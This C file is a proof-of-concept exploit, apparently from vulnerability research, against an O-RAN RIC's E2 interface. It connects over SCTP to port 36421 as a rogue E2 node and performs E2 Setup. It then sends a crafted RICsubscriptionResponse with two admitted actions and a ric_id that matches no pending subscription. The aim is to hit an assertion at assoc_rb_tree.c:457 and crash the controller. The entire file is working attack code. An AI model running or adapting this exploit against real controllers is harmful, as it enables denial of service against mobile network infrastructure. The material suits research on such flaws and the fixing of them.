/* PoC: PA2-SIM-007 — RIC Subscription Response with multiple admitted actions
 * Target: assoc_rb_tree.c:457 — "Trying to extract a key not found in the tree"
 *
 * Strategy: Connect as a rogue E2 node to the RIC E2 port (36421), do E2 Setup,
 * then send a crafted RICsubscriptionResponse with 2 admitted actions and an
 * arbitrary ric_id that doesnt match any pending subscription. The handler at
 * msg_handler_ric.c:113 calls stop_pending_event -> bi_map_extract_right ->
 * assoc_rb_tree_extract which asserts "key not found" at line 457.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "GlobalE2node-ID.h"
#include "GlobalE2node-gNB-ID.h"
#include "RANfunction-Item.h"
#include "E2nodeComponentConfigAddition-Item.h"
#include "E2nodeComponentConfigAddition-List.h"
#include "E2nodeComponentInterfaceNG.h"
#include "E2nodeComponentID.h"
#include "E2nodeComponentConfiguration.h"
#include "RICsubscriptionResponse.h"
#include "RICaction-Admitted-List.h"
#include "RICaction-Admitted-Item.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36421
#define E2AP_PPID   18

static int sfd = -1;

static int sctp_connect_e2(void)
{
    struct sockaddr_in addr;
    sfd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (sfd < 0) { perror("socket"); return -1; }
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);
    if (connect(sfd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect"); close(sfd); return -1;
    }
    return 0;
}

static int send_pdu(E2AP_PDU_t *pdu)
{
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, pdu, buf, sizeof(buf));
    if (er.encoded < 0) {
        fprintf(stderr, "[poc] Encode failed: %s\n",
                er.failed_type ? er.failed_type->name : "?");
        return -1;
    }
    int ret = sctp_sendmsg(sfd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); return -1; }
    printf("[poc] Sent %d bytes\n", ret);
    return ret;
}

static int recv_msg(uint8_t *buf, size_t bufsz)
{
    struct timeval tv = {5, 0};
    setsockopt(sfd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    return sctp_recvmsg(sfd, buf, bufsz, NULL, NULL, &sinfo, &flags);
}

static int send_e2_setup(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 1;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E2setupRequest;
    E2setupRequest_t *req = &im->value.choice.E2setupRequest;

    E2setupRequestIEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 49; ie1->criticality = 0;
    ie1->value.present = E2setupRequestIEs__value_PR_TransactionID;
    ie1->value.choice.TransactionID = 42;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie1);

    E2setupRequestIEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 3; ie2->criticality = 0;
    ie2->value.present = E2setupRequestIEs__value_PR_GlobalE2node_ID;
    GlobalE2node_ID_t *gid = &ie2->value.choice.GlobalE2node_ID;
    gid->present = GlobalE2node_ID_PR_gNB;
    gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));
    gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
    gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x05;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf5;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x01;
    gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[0] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[1] = 0x00;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[2] = 0x0C;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = 0x80;
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie2);

    E2setupRequestIEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 10; ie3->criticality = 0;
    ie3->value.present = E2setupRequestIEs__value_PR_RANfunctions_List;
    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8; rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie3);

    E2setupRequestIEs_t *ie4 = calloc(1, sizeof(*ie4));
    ie4->id = 50; ie4->criticality = 0;
    ie4->value.present = E2setupRequestIEs__value_PR_E2nodeComponentConfigAddition_List;
    E2nodeComponentConfigAddition_ItemIEs_t *cca_ie = calloc(1, sizeof(*cca_ie));
    cca_ie->id = 51; cca_ie->criticality = 0;
    cca_ie->value.present =
        E2nodeComponentConfigAddition_ItemIEs__value_PR_E2nodeComponentConfigAddition_Item;
    E2nodeComponentConfigAddition_Item_t *cca =
        &cca_ie->value.choice.E2nodeComponentConfigAddition_Item;
    cca->e2nodeComponentInterfaceType = E2nodeComponentInterfaceType_ng;
    cca->e2nodeComponentID.present = E2nodeComponentID_PR_e2nodeComponentInterfaceTypeNG;
    E2nodeComponentInterfaceNG_t *ng = calloc(1, sizeof(*ng));
    const char *amf = "amf-poc-pa2";
    ng->amf_name.buf = (uint8_t *)strdup(amf);
    ng->amf_name.size = strlen(amf);
    cca->e2nodeComponentID.choice.e2nodeComponentInterfaceTypeNG = ng;
    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.buf = calloc(1, 1);
    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.buf[0] = 0;
    cca->e2nodeComponentConfiguration.e2nodeComponentRequestPart.size = 1;
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.buf = calloc(1, 1);
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.buf[0] = 0;
    cca->e2nodeComponentConfiguration.e2nodeComponentResponsePart.size = 1;
    ASN_SEQUENCE_ADD(&ie4->value.choice.E2nodeComponentConfigAddition_List.list, cca_ie);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie4);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

static int send_crafted_sub_response(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_successfulOutcome;
    pdu.choice.successfulOutcome = calloc(1, sizeof(SuccessfulOutcome_t));
    SuccessfulOutcome_t *so = pdu.choice.successfulOutcome;
    so->procedureCode = 8;
    so->criticality = 0;
    so->value.present = SuccessfulOutcome__value_PR_RICsubscriptionResponse;

    RICsubscriptionResponse_t *resp = &so->value.choice.RICsubscriptionResponse;

    RICsubscriptionResponse_IEs_t *ie1 = calloc(1, sizeof(*ie1));
    ie1->id = 29;
    ie1->criticality = 0;
    ie1->value.present = RICsubscriptionResponse_IEs__value_PR_RICrequestID;
    ie1->value.choice.RICrequestID.ricRequestorID = 9999;
    ie1->value.choice.RICrequestID.ricInstanceID = 0;
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie1);

    RICsubscriptionResponse_IEs_t *ie2 = calloc(1, sizeof(*ie2));
    ie2->id = 5;
    ie2->criticality = 0;
    ie2->value.present = RICsubscriptionResponse_IEs__value_PR_RANfunctionID;
    ie2->value.choice.RANfunctionID = 148;
    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie2);

    RICsubscriptionResponse_IEs_t *ie3 = calloc(1, sizeof(*ie3));
    ie3->id = 17;
    ie3->criticality = 0;
    ie3->value.present = RICsubscriptionResponse_IEs__value_PR_RICaction_Admitted_List;

    RICaction_Admitted_ItemIEs_t *ai0 = calloc(1, sizeof(*ai0));
    ai0->id = 14;
    ai0->criticality = 1;
    ai0->value.present = RICaction_Admitted_ItemIEs__value_PR_RICaction_Admitted_Item;
    ai0->value.choice.RICaction_Admitted_Item.ricActionID = 0;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RICaction_Admitted_List.list, ai0);

    RICaction_Admitted_ItemIEs_t *ai1 = calloc(1, sizeof(*ai1));
    ai1->id = 14;
    ai1->criticality = 1;
    ai1->value.present = RICaction_Admitted_ItemIEs__value_PR_RICaction_Admitted_Item;
    ai1->value.choice.RICaction_Admitted_Item.ricActionID = 1;
    ASN_SEQUENCE_ADD(&ie3->value.choice.RICaction_Admitted_List.list, ai1);

    ASN_SEQUENCE_ADD(&resp->protocolIEs.list, ie3);

    printf("[poc] Sending RICsubscriptionResponse with 2 admitted actions\n");
    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret > 0 ? 0 : -1;
}

int main(void)
{
    setbuf(stdout, NULL);
    printf("[poc] PA2-SIM-007: subscription response with multiple admitted actions\n");
    printf("[poc] Target: assoc_rb_tree.c:457\n\n");

    if (sctp_connect_e2() < 0) return 1;
    printf("[poc] Connected to RIC E2 port %d.\n", TARGET_PORT);

    printf("[poc] Step 1: E2 Setup Request...\n");
    if (send_e2_setup() < 0) { close(sfd); return 1; }

    usleep(2000000);
    uint8_t rbuf[8192];
    int rlen = recv_msg(rbuf, sizeof(rbuf));
    printf("[poc] E2 Setup Response: %d bytes\n", rlen);

    printf("[poc] Step 2: Crafted subscription response with 2 admitted actions...\n");
    if (send_crafted_sub_response() < 0) {
        printf("[poc] Failed to send.\n");
        close(sfd);
        return 1;
    }

    usleep(3000000);
    printf("[poc] Done.\n");
    close(sfd);
    return 0;
}
